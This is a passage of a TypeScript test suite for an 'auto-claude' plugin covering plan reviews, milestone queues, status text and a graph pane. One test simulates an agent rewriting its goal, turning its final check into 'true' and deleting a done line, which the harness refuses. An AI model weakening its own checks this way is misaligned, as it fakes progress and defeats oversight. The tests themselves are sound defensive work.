    await planned($, w, PLAN)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(reviewPrompts(w)).toHaveLength(1)
    w.files.set(PLAN_PATH, PLAN_SCAN)
    expect(String((await ready($)).result)).toContain('Plan review accepted')
    expect(w.notifies.some(n => n.includes('plan reviewed') && n.includes('deploy'))).toBe(false)
    expect((await cmd($, 'status')).text).toContain('deploys after each merge: `bash scripts/deploy.sh`')
    expect((await cmd($, 'status')).text).not.toContain('gitleaks')
  })

  test('a review that leaves the Deploy, Smoke and Scan lines alone keeps the deploy and says nothing of it (1.62.0)', { timeoutMs: 30_000, options: { planReviewMerges: 1, planReviewHours: 0 } }, async ($, on) => {
    const w = world(on)
    await planned($, w, PLAN_SCAN)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    w.files.set(PLAN_PATH, `${PLAN_SCAN}- 2026-12-15: review: no change\n`)
    expect(String((await ready($)).result)).toContain('Plan review accepted')
    expect(w.notifies.some(n => n.includes('plan reviewed') && n.includes('deploy'))).toBe(false)
    expect((await cmd($, 'status')).text).toContain(`scan \`${OLD_SCAN}\` first`)
    expect((w.files.get(LOG) ?? '').split('\n').find(l => l.includes('"event":"plan-reviewed"'))).not.toContain('"deploy"')
  })

  test('a review that changes the Goal, the final check or a done line is refused until put back', { timeoutMs: 30_000, options: { planReviewMerges: 1, planReviewHours: 0 } }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(reviewPrompts(w)).toHaveLength(1)
    const done = w.files.get(GOALS)!
    w.files.set(PLAN_PATH, PLAN.replace('add and sub work', 'only sub works').replace('python3 -m unittest -q`', 'true`'))
    w.files.set(GOALS, done.replace(/- \[x\] add\(\) returns a\+b[^\n]*\n/, ''))
    const refused = String((await ready($)).result)
    expect(refused).toContain('Not ready')
    expect(refused).toContain('changed ## Goal')
    expect(refused).toContain('put back `python3 -m unittest -q`')
    expect(refused).toContain('done or blocked line')
    expect(w.adds.some(a => a.includes(WT2))).toBe(false)
    w.files.set(PLAN_PATH, PLAN)
    w.files.set(GOALS, done)
    expect(String((await ready($)).result)).toContain('Plan review accepted')
  })

  const REVIEWS = { timeoutMs: 30_000, options: { planReviewMerges: 1, planReviewHours: 0 } }
  const FIX = `- [ ] The cause of PR #91's failure ("add") is fixed on this branch: merged to main broke it. auto-claude pushes it and runs CI again once this is met :: check: t :: base: goal/01-add\n`
  const ISSUE = '- [ ] [AX-1] x: what Linear AX-1 asks is resolved on this branch (read it first: get_issue)\n'

  test('a review with lines auto-claude wrote pending is accepted with them word for word; the planner\'s copy of one, and its own base, are refused (1.82.0)', REVIEWS, async ($, on) => {
    const w = world(on)
    await planned($, w)
    w.files.set(GOALS, `${w.files.get(GOALS)}${ISSUE}${FIX}`)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(reviewPrompts(w)).toHaveLength(1)
    const before = w.files.get(GOALS)!
    w.files.set(GOALS, `${before}${FIX.replace('#91', '#92').replace(' :: check: t', '')}`)
    expect(String((await ready($)).result)).toContain('milestone without a check')
    w.files.set(GOALS, `${before}${ISSUE.replaceAll('AX-1', 'AX-2')}`)
    expect(String((await ready($)).result)).toContain('milestone without a check')
    w.files.set(GOALS, `${before}- [ ] mul() :: check: t :: base: goal/01-add\n`)
    expect(String((await ready($)).result)).toContain('take no ":: base:"')
    w.files.set(GOALS, before.replace(FIX, ''))
    expect(String((await ready($)).result)).toContain('a repair line auto-claude wrote')
    w.files.set(GOALS, before.replace('merged to main broke it', 'the import'))
    expect(String((await ready($)).result)).toContain('a repair line auto-claude wrote')
    w.files.set(GOALS, before)
    expect(String((await ready($)).result)).toContain('Plan review accepted')
    expect(w.files.get(GOALS)).toContain(FIX)
  })

  test('auto_run_done does not end a run under review: it would read as done with its final check never run (1.82.0)', REVIEWS, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(reviewPrompts(w)).toHaveLength(1)
    expect(String((await $.tool.call({ tool: 'mcp__auto-claude__auto_run_done', reason: 'nothing left' } as never)).result)).toContain('A plan review does not end the run')
    expect((await cmd($, 'status')).text).toContain('auto-claude on')
  })

  test('after planReviewHours, the review waits for the milestone being built to end', { options: { planReviewHours: 1, planReviewMerges: 0 }, timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    // The session works on milestone 1 for over an hour (one long turn).
    await turnStart($)
    for (let i = 0; i < 130; i++) await w.clock.advance(TICK)
    await turnEnd($)
    // An hour in, milestone 1 is still built: no review mid-milestone.
    expect(reviewPrompts(w)).toHaveLength(0)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(reviewPrompts(w)).toHaveLength(1)
    expect(reviewPrompts(w)[0]).toContain('h since the plan was last accepted')
    expect(w.adds.some(a => a.includes(WT2))).toBe(false)
  })

  test('a review never accepted goes on with the plan it had', { options: { planReviewMerges: 1, planReviewHours: 0 }, timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(reviewPrompts(w)).toHaveLength(1)
    for (let i = 0; i < 4 * 32; i++) await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('the plan review was not accepted'))).toBe(true)
    expect(w.adds.at(-1)).toBe(`git -C /repo worktree add ${WT2} -b ${BR2} origin/main`)
    expect((await cmd($, 'status')).text).not.toContain('phase stopped')
  })

  test('off by default for a short run: two milestones within 6 h build with no review', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(reviewPrompts(w)).toHaveLength(0)
    expect(w.adds.at(-1)).toContain(WT2)
  })
})

describe('graph command (1.28.0)', () => {
  test('/auto-claude graph draws the queue with where each milestone stands', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const text = (await cmd($, 'graph')).text
    expect(text).toContain('◐ 1. add() returns a+b')
    expect(text).toContain('building')
    expect(text).toContain('○ 2. sub() returns a-b')
    expect(text).toContain('0/2 merged')
    await meet($, w)
    await w.clock.advance(TICK)
    const after = (await cmd($, 'graph')).text
    expect(after).toContain('● 1. add() returns a+b')
  })

  test('the graph opens with how far the run is and ends with its Final check (1.30.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const lines = (await cmd($, 'graph')).text.split('\n')
    expect(lines[0]).toMatch(/^0\/2 merged/)
    expect(lines.findLast(l => l.includes('Final check'))).toBe('○ Final check · pending')
    // The milestone being built is the first thing under the header.
    expect(lines[3]).toMatch(/^│ ◐ 1\. add\(\) returns a\+b/)
  })

  test('/auto-claude graph draws at the width the terminal has as the command runs (1.33.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    for (const columns of [50, 120]) {
      const text = (await $.command.run({ command: 'auto-claude', args: 'graph', origin: { kind: 'composer' }, presentation: { isFullscreen: false, columns } })).text
      const boxes = text.split('\n').filter(l => l.startsWith('┌') || l.startsWith('│') || l.startsWith('└'))
      expect(boxes.length).toBeGreaterThan(0)
      for (const line of boxes) expect(cells(line)).toBe(columns)
    }
  })

  test('with the pane open the run writes its nodes each pulse and the pane follows the node being built (1.31.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    on('ui.panes', () => ({ value: [{ id: 'auto-claude-graph' }] }) as never)
    const PANE = { plugin: 'auto-claude', component: 'Pane', requestId: 'auto-claude-graph', surface: 'terminal', props: { title: 'auto-claude', isFocused: false, bodyColumns: 60, placement: 'dock', scroll: { offset: 0, bodyRows: 4 }, view: {} } } as const
    await planned($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    let ui = await $.ui.mount(PANE)
    expect((await ui.find({ type: 'Button', key: 'node:1' }))?.text).toContain('◐ 1. add() returns a+b')
    await ui.unmount()
    await meet($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    ui = await $.ui.mount(PANE)
    expect((await ui.find({ type: 'Button', key: 'node:1' }))?.text).toContain('● 1. add() returns a+b')
    expect((await ui.find({ type: 'Button', key: 'node:2' }))?.text).toContain('◐ 2. sub() returns a-b')
    await ui.unmount()
  })

  test('with the pane open a stopped run redraws it once: no building node, how it stopped, the Final check not run (1.40.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    on('ui.panes', () => ({ value: [{ id: 'auto-claude-graph' }] }) as never)
    const PANE = { plugin: 'auto-claude', component: 'Pane', requestId: 'auto-claude-graph', surface: 'terminal', props: { title: 'auto-claude', isFocused: false, bodyColumns: 60, placement: 'dock', scroll: { offset: 0, bodyRows: 40 }, view: {} } } as const
    await planned($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    let ui = await $.ui.mount(PANE)
    expect((await ui.find({ type: 'Button', key: 'node:1' }))?.text).toContain('◐ 1. add() returns a+b')
    await ui.unmount()
    await cmd($, 'stop')
    ui = await $.ui.mount(PANE)
    const texts = (await ui.findAll({ type: 'Text' })).map(t => t.text)
    expect(texts.some(t => t.includes('◐'))).toBe(false)
    expect((await ui.find({ type: 'Button', key: 'node:1' }))?.text).toContain('○ 1. add() returns a+b')
    expect(texts.some(t => t.startsWith('■ stopped'))).toBe(true)
    expect(texts.some(t => t.includes('stopped while building'))).toBe(true)
    expect(texts.at(-1)).toBe('○ Final check · not run · run stopped')
    // The clock of the milestone it left does not run on.
    const before = (await cmd($, 'graph')).text
    await w.clock.advance(30 * MIN)
    expect((await cmd($, 'graph')).text).toBe(before)
    expect(before).toContain('■ stopped')
    await ui.unmount()
  })

  const GRAPH = { plugin: 'auto-claude', component: 'Pane', requestId: 'auto-claude-graph', surface: 'terminal', props: { title: 'auto-claude', isFocused: true, bodyColumns: 60, placement: 'dock', scroll: { offset: 0, bodyRows: 40 }, view: {} } } as const
  async function paneRun($: Engine, on: On, bodyColumns = 60) {
    const w = world(on)
    on('ui.panes', () => ({ value: [{ id: 'auto-claude-graph' }] }) as never)
    await planned($, w)
    await w.clock.advance(TICK)
    const ui = await $.ui.mount({ ...GRAPH, props: { ...GRAPH.props, bodyColumns } })
    const texts = async () => (await ui.findAll({ type: 'Text' })).map(t => t.text)
    return { w, ui, texts }
  }
  const press = ($: Engine, key: string) => $.ui.press({ plugin: 'auto-claude', key, requestId: 'auto-claude-graph' })

  test('pressing a node opens its detail, with its full condition and check, and pressing it again closes it (1.32.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const { ui, texts } = await paneRun($, on)
    expect((await ui.find({ type: 'Button', key: 'node:1' }))?.type).toBe('Button')
    expect(await texts()).not.toContain('  condition: add() returns a+b')
    await press($, 'node:1')
    expect(await texts()).toContain('  condition: add() returns a+b')
    expect(await texts()).toContain('  check: python3 -m unittest -q test_add')
    expect((await texts()).some(t => t.includes('condition: sub()'))).toBe(false)
    await press($, 'node:1')
    expect((await texts()).some(t => t.includes('condition: add()'))).toBe(false)
    await ui.unmount()
  })

  test('the details hotkey opens every node at once and closes them all again (1.32.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const { ui, texts } = await paneRun($, on)
    expect((await ui.find({ type: 'Button', key: 'details' }))?.props).toMatchObject({ hotkey: 'd' })
    await press($, 'node:2')
    await press($, 'details')
    for (const c of ['add() returns a+b', 'sub() returns a-b']) expect(await texts()).toContain(`  condition: ${c}`)
    await press($, 'details')
    expect((await texts()).some(t => t.startsWith('  condition:'))).toBe(false)
    await ui.unmount()
  })

  test('which nodes are open is kept in its own state, so a drawing again keeps them open (1.32.0)', async ($, on) => {
    const { ui } = await paneRun($, on)
    await press($, 'node:2')
    await ui.unmount()
    const again = await $.ui.mount({ ...GRAPH, surface: 'desktop' })
    expect((await again.findAll({ type: 'Text' })).map(t => t.text)).toContain('  condition: sub() returns a-b')
    await again.unmount()
  })

  test('an open node in a narrow pane wraps its detail, and shows what it took, no line wider than the pane (1.32.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const { w, ui, texts } = await paneRun($, on, 30)
    await w.clock.advance(5 * MIN)
    await press($, 'node:1')
    const lines = await texts()
    for (const line of lines) expect(cells(line)).toBeLessThanOrEqual(30)
    expect(lines).toContain('  check: python3 -m unittest')
    expect(lines).toContain('  -q test_add')
    expect(lines).toContain('  took: 5m')
    await ui.unmount()
  })

  test('a run planned with no milestones is drawn by /auto-claude graph as a run, not as no run (1.41.0)', async ($, on) => {
    world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    const text = (await cmd($, 'graph')).text
    expect(text).not.toContain('No auto-claude run')
    expect(text).not.toContain('queue is empty')
    expect(text.split('\n')[0]).toBe('planning run 1 · no milestones yet')
  })

  test('no run: nothing to draw', async ($, on) => {
    world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect((await cmd($, 'graph')).text).toContain('No auto-claude run')
  })
})

describe('what a milestone took, in the graph (1.29.0)', () => {
  const STEP_OPUS: TurnStepInput = { turnId: 't1', index: 0, model: 'claude-opus-5-5', effort: 'high', messageCount: 3 }
  function steps(on: On) {
    on('turn.step', async function* (_, e): HookStream<TurnStepChunk, TurnStepResult> {
      return { turnId: e.turnId, index: e.index, answer: 'ok', toolUses: [], stopReason: 'end_turn', usage: { model: e.model, input_tokens: 1000, output_tokens: 500, cache_read_input_tokens: 0, cache_creation_input_tokens: 0 } } as TurnStepResult
    })
  }
  async function drain(stream: HookStream<TurnStepChunk, TurnStepResult>) {
    for (;;) {
      const r = await stream.next()
      if (r.done) return r.value
    }
  }

  test('a milestone being built shows its time, tokens and the model and effort of its steps; a merged one keeps them', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    steps(on)
    await planned($, w)
    await drain($.turn.step(STEP_OPUS))
    await drain($.turn.step({ ...STEP_OPUS, index: 1, model: 'claude-sonnet-5-5', effort: 'medium' } as TurnStepInput))
    await drain($.turn.step({ ...STEP_OPUS, index: 2 }))
    await w.clock.advance(5 * MIN)
    const live = (await cmd($, 'graph')).text
    expect(live).toContain('4.5k tok')
    expect(live).toContain('opus·high +1')
    expect(live).toMatch(/\b5m · 4\.5k tok/)

    await meet($, w)
    await w.clock.advance(TICK)
    const done = (await cmd($, 'graph')).text
    expect(done).toContain('● 1. add() returns a+b')
    expect(done).toContain('4.5k tok · opus·high +1')
    const ev = (w.files.get(LOG) ?? '').split('\n').filter(l => l.includes('"event":"tokens"')).map(l => JSON.parse(l) as Record<string, any>)
    expect(ev.find(e => e.goal === 'add() returns a+b')!.models).toEqual({ 'opus·high': 2, 'sonnet·medium': 1 })
  })
})

describe('one count and one word per state (1.45.0)', () => {
  const AFTER = 'grep -q "CACHE DONE" /data/cache.log'

  test('the status line counts milestones as the graph header: a merged line, not one met and still in CI', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await planned($, w)
    await meet($, w)
    await w.clock.advance(TICK)
    const header = (await cmd($, 'graph')).text.split('\n')[0]!
    expect(header).toMatch(/^0\/2 merged/)
    expect(w.files.get(PIECE)).toMatch(/·M0\/2·PR#7$/)
    expect((await cmd($, 'status')).text).toContain('queue: 0/2 merged, 0 blocked')
  })

  test('a held wait reads blocked in its queue note, what the person is told and the summary', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.cmdExit.set(AFTER, 1)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, `- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] record the cache :: check: true :: after: ${AFTER} :: within: 30m\n`)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(66 * MIN)
    expect(w.files.get(GOALS)).toMatch(/- \[!\] record the cache .*<!-- blocked \S+: waited/)
    expect(w.notifies.some(n => n.includes('blocked: record the cache'))).toBe(true)
    expect(w.notifies.some(n => /\bheld: record the cache/.test(n))).toBe(false)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    const status = (await cmd($, 'status')).text
    expect(status).toContain('1 merged, 0 held, 1 blocked')
    expect(status).toContain('queue: 1/2 merged, 1 blocked')
  })

  test('status names states as the graph does, never by their raw names', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await planned($, w)
    await meet($, w)
    await meet($, w)
    await w.clock.advance(TICK)
    const status = (await cmd($, 'status')).text
    expect(status).toContain('- in CI PR #7: add() returns a+b')
    expect(status).toContain('- waiting on PR #7: sub() returns a-b')
    expect(status).not.toMatch(/^- (ci|push|fixing|stacked|awaiting-human|held)\b/m)
  })
})

describe('a pane in a session that does not drive the run (1.46.0)', () => {
  const PANE = { plugin: 'auto-claude', component: 'Pane', requestId: 'auto-claude-graph', surface: 'terminal', props: { title: 'auto-claude', isFocused: false, bodyColumns: 60, placement: 'dock', scroll: { offset: 0, bodyRows: 40 }, view: {} } } as const
  const texts = async ($: Engine) => {
    const ui = await $.ui.mount(PANE)
    const out = (await ui.findAll({ type: 'Text' })).map(t => t.text)
    await ui.unmount()
    return out
  }
  const other = (beatAt: number) => ({ on: true, phase: 'run', root: '/repo', sessionId: 'driver-session', hint: '', round: 1, startedAt: 0, beatAt, remote: 'origin', defaultBranch: 'main', ciMode: 'local', logOffset: 0, started: 0, finished: 0, worktrees: {}, ships: [], fixes: {}, merges: 0, held: 0, queueEmpty: false })

  test('the driving session renews its drawn stamp each pulse, so its own pane never reads drawn Nm ago', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    on('ui.panes', () => ({ value: [{ id: 'auto-claude-graph' }] }) as never)
    on('ui.open', () => ({ value: { isPlaced: true } }) as never)
    await planned($, w)
    expect((await cmd($, 'graph')).text).toContain('this session drives the run, so the pane follows it')
    for (let i = 0; i < 20; i++) await w.clock.advance(TICK)
    expect((await texts($)).some(t => t.startsWith('drawn '))).toBe(false)
  })

  test('in a session that does not own the run the graph is a snapshot: the reply names the driving session, and the pane says how old it is', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on, { 'auto:/repo': other(0) })
    w.files.set(GOALS, QUEUE)
    on('ui.panes', () => ({ value: [{ id: 'auto-claude-graph' }] }) as never)
    on('ui.open', () => ({ value: { isPlaced: true } }) as never)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    const reply = (await cmd($, 'graph')).text
    expect(reply).toContain('as a snapshot: session driver-s drives the run, and the pane follows the run only in that session')
    expect(reply).not.toContain('follows the run)')
    expect((await texts($)).some(t => t.startsWith('drawn '))).toBe(false)
    for (let i = 0; i < 8; i++) await w.clock.advance(TICK)
    expect((await texts($))[1]).toMatch(/^drawn [34]m ago$/)
  })

  test('an orphaned run is drawn in the pane of a session that does not own it with its alarm, and the piece reads orphaned with its age', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on, { 'auto:/repo': other(-20 * MIN) })
    w.files.set(GOALS, QUEUE)
    w.files.set('/repo/.claude/auto-claude.stop', '')
    on('ui.panes', () => ({ value: [{ id: 'auto-claude-graph' }] }) as never)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
    expect(w.files.get(PIECE)).toMatch(/^!auto·orphaned 2[0-2]m$/)
    const pane = await texts($)
    expect(pane[1]).toMatch(/^!stalled: orphaned 2[0-2]m$/)
    expect(pane.some(t => t.startsWith('drawn '))).toBe(false)
    expect(w.notifies.filter(n => n.includes('went quiet'))).toHaveLength(1)
  })
})
